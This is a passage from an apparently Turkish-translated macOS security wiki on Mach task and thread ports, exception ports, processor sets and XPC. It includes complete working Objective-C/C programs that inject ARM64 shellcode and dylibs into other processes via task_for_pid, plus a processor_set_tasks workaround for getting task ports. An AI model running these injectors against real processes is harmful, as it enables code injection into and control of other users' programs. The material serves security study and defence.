Şuradan [buraya](https://web.mit.edu/darwin/src/modules/xnu/osfmk/man/task_get_special_port.html):<sup>[[8]](#references)</sup>

- **TASK_KERNEL_PORT**\[görevin kendisine gönderme hakkı]: Bu görevi denetlemek için kullanılan bağlantı noktasıdır. Görevi etkileyen iletileri göndermek için kullanılır. **mach_task_self tarafından döndürülen bağlantı noktasıdır (aşağıdaki Görev Bağlantı Noktaları bölümüne bakın)**.
- **TASK_BOOTSTRAP_PORT**\[bootstrap gönderme hakkı]: Görevin bootstrap bağlantı noktasıdır. Diğer sistem hizmeti bağlantı noktalarının döndürülmesini isteyen iletileri göndermek için kullanılır.
- **TASK_HOST_NAME_PORT**\[ana makinenin kendisine gönderme hakkı]: İçinde bulunulan ana makine hakkında bilgi istemek için kullanılan bağlantı noktasıdır. **mach_host_self** tarafından döndürülen bağlantı noktasıdır.
- **TASK_WIRED_LEDGER_PORT**\[defter gönderme hakkı]: Bu görevin sabitlenmiş çekirdek belleğini aldığı kaynağı adlandıran bağlantı noktasıdır.
- **TASK_PAGED_LEDGER_PORT**\[defter gönderme hakkı]: Bu görevin varsayılan bellek yöneticisi belleğini aldığı kaynağı adlandıran bağlantı noktasıdır.

### <span class="translation-source-anchor" id="task-ports"></span>Görev Bağlantı Noktaları

Başlangıçta Mach'te "süreçler" yoktu; bunun yerine, iş parçacıkları için bir tür kapsayıcı olarak düşünülen "görevler" vardı. Mach, BSD ile birleştirildiğinde **her görev bir BSD süreciyle eşleştirildi**. Dolayısıyla her BSD süreci, süreç olabilmek için gereken ayrıntılara sahiptir; her Mach görevinin de kendi iç işleyişi vardır (var olmayan pid 0, yani `kernel_task` hariç).

Bununla ilgili çok ilginç iki işlev vardır:<sup>[[7]](#references)</sup>

- `task_for_pid(target_task_port, pid, &task_port_of_pid)`: Belirtilen `pid` ile ilişkili görevin task portu için bir SEND hakkı alır ve bunu belirtilen `target_task_port`'a verir (bu genellikle `mach_task_self()` kullanmış olan çağıran görevin portudur; ancak başka bir göreve ait bir SEND portu da olabilir.)
- `pid_for_task(task, &pid)`: Bir göreve ait SEND hakkı verildiğinde, bu görevin hangi PID ile ilişkili olduğunu bulur.

Görevin içinde işlem yapabilmek için görev, `mach_task_self()` çağrısıyla kendisine ait bir `SEND` hakkı edinmeliydi (`task_self_trap` (28) işlevini kullanır). Bu izinle görev, aşağıdakiler gibi çeşitli işlemler yapabilir:

- `task_threads`: Görevin iş parçacıklarına ait tüm görev portları için SEND hakkı alır
- `task_info`: Bir görev hakkında bilgi alır
- `task_suspend/resume`: Bir görevi askıya alır veya sürdürür
- `task_[get/set]_special_port`
- `thread_create`: Bir iş parçacığı oluşturur
- `task_[get/set]_state`: Görev durumunu denetler
- ve daha fazlasını [**mach/task.h**](https://github.com/phracker/MacOSX-SDKs/blob/master/MacOSX11.3.sdk/System/Library/Frameworks/Kernel.framework/Versions/A/Headers/mach/task.h) dosyasında bulabilirsiniz

> [!CAUTION]
> Bir **başka göreve** ait görev portu için SEND hakkıyla, başka bir görev üzerinde de bu tür işlemlerin yapılabileceğini unutmayın.

Ayrıca görev portu, **`vm_map`** portudur; bu da çağıranın `vm_read()` ve `vm_write()` gibi işlevlerle bir görevin içindeki belleği **okumasına ve değiştirmesine** olanak tanır. Bu, başka bir görevin görev portu üzerinde SEND haklarına sahip bir görevin **o göreve kod enjekte edebileceği** anlamına gelir.

**Çekirdeğin de bir görev** olduğunu unutmayın; biri **`kernel_task`** üzerinde **SEND izinleri** elde etmeyi başarırsa, çekirdeğe istediği her şeyi çalıştırabilir (jailbreak'ler).

- Çağıran görevin bu portunun **adını almak** için `mach_task_self()` işlevini çağırın. Bu port yalnızca **`exec()`** boyunca **devralınır** ; `fork()` ile oluşturulan yeni bir görev yeni bir görev portu edinir (özel durum olarak, bir suid ikilisinde `exec()` sonrasında da yeni bir görev portu edinilir). Bir görev oluşturup onun portunu edinmenin tek yolu, `fork()` işlemi sırasında ["port değiştirme dansı"](https://robert.sesek.com/2014/1/changes_to_xnu_mach_ipc.html) yapmaktır.
- Porta erişim kısıtlamaları şunlardır (ikili dosya `AppleMobileFileIntegrity` içindeki `macos_task_policy`'den):
  - Uygulama **`com.apple.security.get-task-allow` yetkisine** sahipse, **aynı kullanıcıya ait süreçler görev portuna erişebilir** (genellikle hata ayıklama için Xcode tarafından eklenir). **Noter onayı** süreci bunun üretim sürümlerinde kullanılmasına izin vermez.
  - **`com.apple.system-task-ports`** yetkisine sahip uygulamalar, çekirdek hariç **herhangi bir sürecin görev portunu** edinebilir. Eski sürümlerde bu yetkinin adı **`task_for_pid-allow`** idi. Bu yetki yalnızca Apple uygulamalarına verilir.
  - **Root,** **güçlendirilmiş** çalışma zamanı ile derlenmemiş (ve Apple'a ait olmayan) uygulamaların görev portlarına **erişebilir** .

**Görev adı portu:** _Görev portunun_ ayrıcalıksız bir sürümüdür. Göreve başvurur ancak görevin denetlenmesine izin vermez. Bu port üzerinden kullanılabilir görünen tek şey `task_info()` işlevi.

### <span class="translation-source-anchor" id="thread-ports"></span>İş Parçacığı Portları

İş parçacıklarının da ilişkili portları vardır. Bu portlar, **`task_threads`** çağrısını yapan görevden ve `processor_set_threads` ile işlemci kümesinden görülebilir. İş parçacığı portuna yönelik bir SEND hakkı, `thread_act` alt sistemindeki şu işlevlerin kullanılmasına olanak tanır:

- `thread_terminate`
- `thread_[get/set]_state`
- `act_[get/set]_state`
- `thread_[suspend/resume]`
- `thread_info`
- ...

Herhangi bir iş parçacığı bu portu **`mach_thread_sef`** çağrısıyla alabilir.

### <span class="translation-source-anchor" id="shellcode-injection-in-thread-via-task-port"></span>Görev portu üzerinden iş parçacığına kabuk kodu enjekte etme

Kabuk kodunu şuradan alabilirsiniz:


{{#ref}}
../../macos-apps-inspecting-debugging-and-fuzzing/arm64-basic-assembly.md
{{#endref}}

{{#tabs}}
{{#tab name="mysleep.m"}}

```objectivec
// clang -framework Foundation mysleep.m -o mysleep
// codesign --entitlements entitlements.plist -s - mysleep

#import <Foundation/Foundation.h>

double performMathOperations() {
    double result = 0;
    for (int i = 0; i < 10000; i++) {
        result += sqrt(i) * tan(i) - cos(i);
    }
    return result;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        NSLog(@"Process ID: %d", [[NSProcessInfo processInfo]
processIdentifier]);
        while (true) {
            [NSThread sleepForTimeInterval:5];

            performMathOperations();  // Silent action

            [NSThread sleepForTimeInterval:5];
        }
    }
    return 0;
}
```

{{#endtab}}

{{#tab name="entitlements.plist"}}

```xml
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>com.apple.security.get-task-allow</key>
    <true/>
</dict>
</plist>
```

{{#endtab}}
{{#endtabs}}

Önceki programı **derleyin** ve aynı kullanıcıyla kod enjekte edebilmek için **yetkilendirmeleri** ekleyin (aksi takdirde **sudo** kullanmanız gerekir).<sup>[[3]](#references)</sup>

<details>

<summary>sc_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit sc_injector.m -o sc_injector
// Based on https://gist.github.com/knightsc/45edfc4903a9d2fa9f5905f60b02ce5a?permalink_comment_id=2981669
// and on https://newosxbook.com/src.jl?tree=listings&file=inject.c


#import <Foundation/Foundation.h>
#import <AppKit/AppKit.h>
#include <mach/mach_vm.h>
#include <sys/sysctl.h>


#ifdef __arm64__

kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128

// ARM64 shellcode that executes touch /tmp/lalala
char injectedCode[] = "\xff\x03\x01\xd1\xe1\x03\x00\x91\x60\x01\x00\x10\x20\x00\x00\xf9\x60\x01\x00\x10\x20\x04\x00\xf9\x40\x01\x00\x10\x20\x08\x00\xf9\x3f\x0c\x00\xf9\x80\x00\x00\x10\xe2\x03\x1f\xaa\x70\x07\x80\xd2\x01\x00\x00\xd4\x2f\x62\x69\x6e\x2f\x73\x68\x00\x2d\x63\x00\x00\x74\x6f\x75\x63\x68\x20\x2f\x74\x6d\x70\x2f\x6c\x61\x6c\x61\x6c\x61\x00";


int inject(pid_t pid){

    task_t remoteTask;

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
	return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
	fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
	return (-4);
    }

    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}

pid_t pidForProcessName(NSString *processName) {
    NSArray *arguments = @[@"pgrep", processName];
    NSTask *task = [[NSTask alloc] init];
    [task setLaunchPath:@"/usr/bin/env"];
    [task setArguments:arguments];

    NSPipe *pipe = [NSPipe pipe];
    [task setStandardOutput:pipe];

    NSFileHandle *file = [pipe fileHandleForReading];

    [task launch];

    NSData *data = [file readDataToEndOfFile];
    NSString *string = [[NSString alloc] initWithData:data encoding:NSUTF8StringEncoding];

    return (pid_t)[string integerValue];
}

BOOL isStringNumeric(NSString *str) {
    NSCharacterSet* nonNumbers = [[NSCharacterSet decimalDigitCharacterSet] invertedSet];
    NSRange r = [str rangeOfCharacterFromSet: nonNumbers];
    return r.location == NSNotFound;
}

int main(int argc, const char * argv[]) {
    @autoreleasepool {
        if (argc < 2) {
            NSLog(@"Usage: %s <pid or process name>", argv[0]);
            return 1;
        }

        NSString *arg = [NSString stringWithUTF8String:argv[1]];
        pid_t pid;

        if (isStringNumeric(arg)) {
            pid = [arg intValue];
        } else {
            pid = pidForProcessName(arg);
            if (pid == 0) {
                NSLog(@"Error: Process named '%@' not found.", arg);
                return 1;
            }
            else{
                printf("Found PID of process '%s': %d\n", [arg UTF8String], pid);
            }
        }

        inject(pid);
    }

    return 0;
}
```

</details>

```bash
gcc -framework Foundation -framework Appkit sc_inject.m -o sc_inject
./inject <pi or string>
```

> [!TIP]
> Bunun iOS'te çalışması için, belleği yazılabilir ve yürütülebilir hâle getirebilmek üzere `dynamic-codesigning` yetkilendirmesine ihtiyacınız vardır.

### <span class="translation-source-anchor" id="task-port-üzerinden-threade-dylib-injection"></span><span class="translation-source-anchor" id="dylib-injection-in-thread-via-task-port"></span>Görev portu üzerinden iş parçacığına dylib enjekte etme

macOS'te **iş parçacıkları** , **Mach** aracılığıyla veya **POSIX `pthread` API'si** kullanılarak değiştirilebilir. Önceki enjeksiyonda oluşturduğumuz iş parçacığı Mach API'si kullanılarak oluşturulmuştu; bu nedenle **POSIX uyumlu değildir**.

Yalnızca Mach ile çalıştığı için POSIX uyumlu API'lerle çalışması **gerekmiyordu** ; bu sayede bir komutu yürütmek üzere **basit bir kabuk kodu enjekte etmek** mümkün oldu. **Daha karmaşık enjeksiyonlarda** , **iş parçacığının** aynı zamanda **POSIX uyumlu** olması gerekir.

Bu nedenle, **iş parçacığını geliştirmek** için **`pthread_create_from_mach_thread`** çağrısı yapılmalıdır; bu işlev **geçerli bir pthread oluşturur**. Ardından bu yeni pthread, sistemden bir dylib **yüklemek** için **dlopen çağrısı yapabilir** . Böylece farklı eylemler gerçekleştirmek için yeni kabuk kodu yazmak yerine özel kitaplıklar yüklemek mümkün olur.<sup>[[2]](#references)</sup>

(Örneğin, günlük kaydı oluşturan ve ardından dinleyebileceğiniz kitaplık gibi) **örnek dylib'leri** şurada bulabilirsiniz:


{{#ref}}
../macos-library-injection/macos-dyld-hijacking-and-dyld_insert_libraries.md
{{#endref}}

<details>

<summary>dylib_injector.m</summary>

```objectivec
// gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
// Based on http://newosxbook.com/src.jl?tree=listings&file=inject.c
#include <dlfcn.h>
#include <stdio.h>
#include <unistd.h>
#include <sys/types.h>
#include <mach/mach.h>
#include <mach/error.h>
#include <errno.h>
#include <stdlib.h>
#include <sys/sysctl.h>
#include <sys/mman.h>

#include <sys/stat.h>
#include <pthread.h>


#ifdef __arm64__
//#include "mach/arm/thread_status.h"

// Apple says: mach/mach_vm.h:1:2: error: mach_vm.h unsupported
// And I say, bullshit.
kern_return_t mach_vm_allocate
(
        vm_map_t target,
        mach_vm_address_t *address,
        mach_vm_size_t size,
        int flags
);

kern_return_t mach_vm_write
(
        vm_map_t target_task,
        mach_vm_address_t address,
        vm_offset_t data,
        mach_msg_type_number_t dataCnt
);


#else
#include <mach/mach_vm.h>
#endif


#define STACK_SIZE 65536
#define CODE_SIZE 128


char injectedCode[] =

    // "\x00\x00\x20\xd4" // BRK X0     ; // useful if you need a break :)

    // Call pthread_set_self

    "\xff\x83\x00\xd1" // SUB SP, SP, #0x20         ; Allocate 32 bytes of space on the stack for local variables
    "\xFD\x7B\x01\xA9" // STP X29, X30, [SP, #0x10] ; Save frame pointer and link register on the stack
    "\xFD\x43\x00\x91" // ADD X29, SP, #0x10        ; Set frame pointer to current stack pointer
    "\xff\x43\x00\xd1" // SUB SP, SP, #0x10         ; Space for the
    "\xE0\x03\x00\x91" // MOV X0, SP                ; (arg0)Store in the stack the thread struct
    "\x01\x00\x80\xd2" // MOVZ X1, 0                ; X1 (arg1) = 0;
    "\xA2\x00\x00\x10" // ADR X2, 0x14              ; (arg2)12bytes from here, Address where the new thread should start
    "\x03\x00\x80\xd2" // MOVZ X3, 0                ; X3 (arg3) = 0;
    "\x68\x01\x00\x58" // LDR X8, #44               ; load address of PTHRDCRT (pthread_create_from_mach_thread)
    "\x00\x01\x3f\xd6" // BLR X8                    ; call pthread_create_from_mach_thread
    "\x00\x00\x00\x14" // loop: b loop              ; loop forever

    // Call dlopen with the path to the library
    "\xC0\x01\x00\x10"  // ADR X0, #56  ; X0 => "LIBLIBLIB...";
    "\x68\x01\x00\x58"  // LDR X8, #44 ; load DLOPEN
    "\x01\x00\x80\xd2"  // MOVZ X1, 0 ; X1 = 0;
    "\x29\x01\x00\x91"  // ADD   x9, x9, 0  - I left this as a nop
    "\x00\x01\x3f\xd6"  // BLR X8     ; do dlopen()

    // Call pthread_exit
    "\xA8\x00\x00\x58"  // LDR X8, #20 ; load PTHREADEXT
    "\x00\x00\x80\xd2"  // MOVZ X0, 0 ; X1 = 0;
    "\x00\x01\x3f\xd6"  // BLR X8     ; do pthread_exit

    "PTHRDCRT"  // <-
    "PTHRDEXT"  // <-
    "DLOPEN__"  // <-
    "LIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIBLIB"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00"
    "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" "\x00" ;




int inject(pid_t pid, const char *lib) {

    task_t remoteTask;
    struct stat buf;

    // Check if the library exists
    int rc = stat (lib, &buf);

    if (rc != 0)
    {
        fprintf (stderr, "Unable to open library file %s (%s) - Cannot inject\n", lib,strerror (errno));
        //return (-9);
    }

    // Get access to the task port of the process we want to inject into
    kern_return_t kr = task_for_pid(mach_task_self(), pid, &remoteTask);
    if (kr != KERN_SUCCESS) {
        fprintf (stderr, "Unable to call task_for_pid on pid %d: %d. Cannot continue!\n",pid, kr);
        return (-1);
    }
    else{
        printf("Gathered privileges over the task port of process: %d\n", pid);
    }

    // Allocate memory for the stack
    mach_vm_address_t remoteStack64 = (vm_address_t) NULL;
    mach_vm_address_t remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate(remoteTask, &remoteStack64, STACK_SIZE, VM_FLAGS_ANYWHERE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote stack in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }
    else
    {

        fprintf (stderr, "Allocated remote stack @0x%llx\n", remoteStack64);
    }

    // Allocate memory for the code
    remoteCode64 = (vm_address_t) NULL;
    kr = mach_vm_allocate( remoteTask, &remoteCode64, CODE_SIZE, VM_FLAGS_ANYWHERE );

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to allocate memory for remote code in thread: Error %s\n", mach_error_string(kr));
        return (-2);
    }


    // Patch shellcode

    int i = 0;
    char *possiblePatchLocation = (injectedCode );
    for (i = 0 ; i < 0x100; i++)
    {

        // Patching is crude, but works.
        //
        extern void *_pthread_set_self;
        possiblePatchLocation++;


        uint64_t addrOfPthreadCreate = dlsym ( RTLD_DEFAULT, "pthread_create_from_mach_thread"); //(uint64_t) pthread_create_from_mach_thread;
        uint64_t addrOfPthreadExit = dlsym (RTLD_DEFAULT, "pthread_exit"); //(uint64_t) pthread_exit;
        uint64_t addrOfDlopen = (uint64_t) dlopen;

        if (memcmp (possiblePatchLocation, "PTHRDEXT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadExit,8);
            printf ("Pthread exit  @%llx, %llx\n", addrOfPthreadExit, pthread_exit);
        }

        if (memcmp (possiblePatchLocation, "PTHRDCRT", 8) == 0)
        {
            memcpy(possiblePatchLocation, &addrOfPthreadCreate,8);
            printf ("Pthread create from mach thread @%llx\n", addrOfPthreadCreate);
        }

        if (memcmp(possiblePatchLocation, "DLOPEN__", 6) == 0)
        {
            printf ("DLOpen @%llx\n", addrOfDlopen);
            memcpy(possiblePatchLocation, &addrOfDlopen, sizeof(uint64_t));
        }

        if (memcmp(possiblePatchLocation, "LIBLIBLIB", 9) == 0)
        {
            strcpy(possiblePatchLocation, lib );
        }
    }

	// Write the shellcode to the allocated memory
    kr = mach_vm_write(remoteTask,                   // Task port
	                   remoteCode64,                 // Virtual Address (Destination)
	                   (vm_address_t) injectedCode,  // Source
	                    0xa9);                       // Length of the source


    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to write remote thread memory: Error %s\n", mach_error_string(kr));
        return (-3);
    }


    // Set the permissions on the allocated code memory
    kr  = vm_protect(remoteTask, remoteCode64, 0x70, FALSE, VM_PROT_READ | VM_PROT_EXECUTE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's code: Error %s\n", mach_error_string(kr));
        return (-4);
    }

    // Set the permissions on the allocated stack memory
    kr  = vm_protect(remoteTask, remoteStack64, STACK_SIZE, TRUE, VM_PROT_READ | VM_PROT_WRITE);

    if (kr != KERN_SUCCESS)
    {
        fprintf(stderr,"Unable to set memory permissions for remote thread's stack: Error %s\n", mach_error_string(kr));
        return (-4);
    }


    // Create thread to run shellcode
    struct arm_unified_thread_state remoteThreadState64;
    thread_act_t         remoteThread;

    memset(&remoteThreadState64, '\0', sizeof(remoteThreadState64) );

    remoteStack64 += (STACK_SIZE / 2); // this is the real stack
        //remoteStack64 -= 8;  // need alignment of 16

    const char* p = (const char*) remoteCode64;

    remoteThreadState64.ash.flavor = ARM_THREAD_STATE64;
    remoteThreadState64.ash.count = ARM_THREAD_STATE64_COUNT;
    remoteThreadState64.ts_64.__pc = (u_int64_t) remoteCode64;
    remoteThreadState64.ts_64.__sp = (u_int64_t) remoteStack64;

    printf ("Remote Stack 64  0x%llx, Remote code is %p\n", remoteStack64, p );

    kr = thread_create_running(remoteTask, ARM_THREAD_STATE64, // ARM_THREAD_STATE64,
    (thread_state_t) &remoteThreadState64.ts_64, ARM_THREAD_STATE64_COUNT , &remoteThread );

    if (kr != KERN_SUCCESS) {
        fprintf(stderr,"Unable to create remote thread: error %s", mach_error_string (kr));
        return (-3);
    }

    return (0);
}



int main(int argc, const char * argv[])
{
    if (argc < 3)
	{
		fprintf (stderr, "Usage: %s _pid_ _action_\n", argv[0]);
		fprintf (stderr, "   _action_: path to a dylib on disk\n");
		exit(0);
	}

    pid_t pid = atoi(argv[1]);
    const char *action = argv[2];
    struct stat buf;

    int rc = stat (action, &buf);
    if (rc == 0) inject(pid,action);
    else
    {
        fprintf(stderr,"Dylib not found\n");
    }

}
```

</details>

```bash
gcc -framework Foundation -framework Appkit dylib_injector.m -o dylib_injector
./inject <pid-of-mysleep> </path/to/lib.dylib>
```

### <span class="translation-source-anchor" id="thread-hijacking-via-task-port"></span>Görev portu üzerinden iş parçacığını ele geçirme <a href="#step-1-thread-hijacking" id="step-1-thread-hijacking"></a>

Bu teknikte süreçteki bir iş parçacığı ele geçirilir:


{{#ref}}
macos-thread-injection-via-task-port.md
{{#endref}}

### <span class="translation-source-anchor" id="task-port-injection-detection"></span>Görev portu enjeksiyonunun tespiti

`task_for_pid` veya `thread_create_*` çağrıldığında, çekirdekteki task yapısında bir sayaç artırılır. Bu sayaca kullanıcı modundan task_info(task, TASK_EXTMOD_INFO, ...) çağrısıyla erişilebilir.

## <span class="translation-source-anchor" id="exception-ports"></span>İstisna Portları

Bir iş parçacığında istisna oluştuğunda, bu istisna iş parçacığının belirlenmiş istisna portuna gönderilir. İş parçacığı bunu işleyemezse, görev istisna portlarına gönderilir. Görev bunu işleyemezse, launchd tarafından yönetilen ana makine portuna gönderilir (burada onaylanır). Buna istisna triyajı denir.

Genellikle düzgün işlenmezse raporun sonunda ReportCrash arka plan programı tarafından işleneceğini unutmayın. Ancak aynı görevdeki başka bir iş parçacığının istisnayı yönetmesi mümkündür; `PLCreashReporter` gibi kilitlenme raporlama araçları bunu yapar.

## <span class="translation-source-anchor" id="other-objects"></span>Diğer Nesneler

### <span class="translation-source-anchor" id="clock"></span>Saat

Herhangi bir kullanıcı saatle ilgili bilgilere erişebilir; ancak saati ayarlamak veya diğer ayarları değiştirmek için root olmak gerekir.

Bilgi almak için `clock` alt sistemindeki `clock_get_time`, `clock_get_attributtes` veya `clock_alarm` gibi işlevler çağrılabilir.\
Değerleri değiştirmek için `clock_priv` alt sistemi `clock_set_time` ve `clock_set_attributes` gibi işlevlerle kullanılabilir.

### <span class="translation-source-anchor" id="processors-and-processor-set"></span>İşlemciler ve İşlemci Kümesi

İşlemci API'leri, `processor_start`, `processor_exit`, `processor_info` ve `processor_get_assignment` gibi işlevler aracılığıyla tek bir mantıksal işlemcinin kontrol edilmesini sağlar.

Ayrıca **işlemci kümesi** API'leri, birden fazla işlemciyi bir grupta toplamanın yolunu sunar. **`processor_set_default`** çağrılarak varsayılan işlemci kümesi alınabilir.\
İşlemci kümesiyle etkileşim kurmak için bazı ilgi çekici API'ler şunlardır:

- `processor_set_statistics`
- `processor_set_tasks`: İşlemci kümesindeki tüm görevlerin gönderme haklarından oluşan bir dizi döndürür
- `processor_set_threads`: İşlemci kümesindeki tüm iş parçacıklarının gönderme haklarından oluşan bir dizi döndürür
- `processor_set_stack_usage`
- `processor_set_info`

[**bu gönderide**](https://reverse.put.as/2014/05/05/about-the-processor_set_tasks-access-to-kernel-memory-vulnerability/) belirtildiği gibi, geçmişte bu, **`processor_set_tasks`** işlevini çağırarak ve her işlem için bir ana makine bağlantı noktası edinerek, diğer işlemlerin görev bağlantı noktalarını ele geçirip onları denetlemek için daha önce bahsedilen korumayı aşmaya olanak tanıyordu.<sup>[[10]](#references)</sup>\
Günümüzde bu işlevi kullanmak için root yetkisi gerekir ve bu koruma altındadır; dolayısıyla bu bağlantı noktalarını yalnızca korumasız işlemler için edinebilirsiniz.<sup>[[10]](#references)</sup>

Şununla deneyebilirsiniz:

<details>

<summary><strong>processor_set_tasks kodu</strong></summary>

````c
// Main part of the code from https://newosxbook.com/articles/PST2.html
//gcc ./port_pid.c -o port_pid

#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>
#include <sys/sysctl.h>
#include <libproc.h>
#include <mach/mach.h>
#include <errno.h>
#include <string.h>
#include <mach/exception_types.h>
#include <mach/mach_host.h>
#include <mach/host_priv.h>
#include <mach/processor_set.h>
#include <mach/mach_init.h>
#include <mach/mach_port.h>
#include <mach/vm_map.h>
#include <mach/task.h>
#include <mach/task_info.h>
#include <mach/mach_traps.h>
#include <mach/mach_error.h>
#include <mach/thread_act.h>
#include <mach/thread_info.h>
#include <mach-o/loader.h>
#include <mach-o/nlist.h>
#include <sys/ptrace.h>

mach_port_t task_for_pid_workaround(int Pid)
{

  host_t        myhost = mach_host_self(); // host self is host priv if you're root anyway..
  mach_port_t   psDefault;
  mach_port_t   psDefault_control;

  task_array_t  tasks;
  mach_msg_type_number_t numTasks;
  int i;

   thread_array_t       threads;
   thread_info_data_t   tInfo;

  kern_return_t kr;

  kr = processor_set_default(myhost, &psDefault);

  kr = host_processor_set_priv(myhost, psDefault, &psDefault_control);
 if (kr != KERN_SUCCESS) { fprintf(stderr, "host_processor_set_priv failed with error %x\n", kr);
         mach_error("host_processor_set_priv",kr); exit(1);}

  printf("So far so good\n");

  kr = processor_set_tasks(psDefault_control, &tasks, &numTasks);
  if (kr != KERN_SUCCESS) { fprintf(stderr,"processor_set_tasks failed with error %x\n",kr); exit(1); }

  for (i = 0; i < numTasks; i++)
        {
                int pid;
                pid_for_task(tasks[i], &pid);
                printf("TASK %d PID :%d\n", i,pid);
				char pathbuf[PROC_PIDPATHINFO_MAXSIZE];
				if (proc_pidpath(pid, pathbuf, sizeof(pathbuf)) > 0) {
					printf("Command line: %s\n", pathbuf);
				} else {
					printf("proc_pidpath failed: %s\n", strerror(errno));
				}
            if (pid == Pid){
                printf("Found\n");
                return (tasks[i]);
            }
        }

   return (MACH_PORT_NULL);
} // end workaround



int main(int argc, char *argv[]) {
    /*if (argc != 2) {
        fprintf(stderr, "Usage: %s <PID>\n", argv[0]);
        return 1;
    }

    pid_t pid = atoi(argv[1]);
    if (pid <= 0) {
        fprintf(stderr, "Invalid PID. Please enter a numeric value greater than 0.\n");
        return 1;
    }*/

    int pid = 1;

    task_for_pid_workaround(pid);
    return 0;
}

```
````

</details>

## XPC

### <span class="translation-source-anchor" id="basic-information-1"></span>Temel Bilgiler

XNU (macOS tarafından kullanılan çekirdek) Süreçler Arası İletişim anlamına gelen XPC, macOS ve iOS'ta **süreçler arasında iletişim** kurmak için kullanılan bir çerçevedir. XPC, sistemde **farklı süreçler arasında güvenli ve eşzamansız yöntem çağrıları** yapılmasını sağlayan bir mekanizma sunar. Apple'ın güvenlik paradigmasının bir parçası olarak, her **bileşenin** işini yapmak için **yalnızca ihtiyaç duyduğu izinlerle** çalıştığı ve böylece güvenliği ihlal edilmiş bir sürecin yol açabileceği olası zararı sınırlayan **ayrıcalıkları ayrıştırılmış uygulamaların oluşturulmasına** olanak tanır.

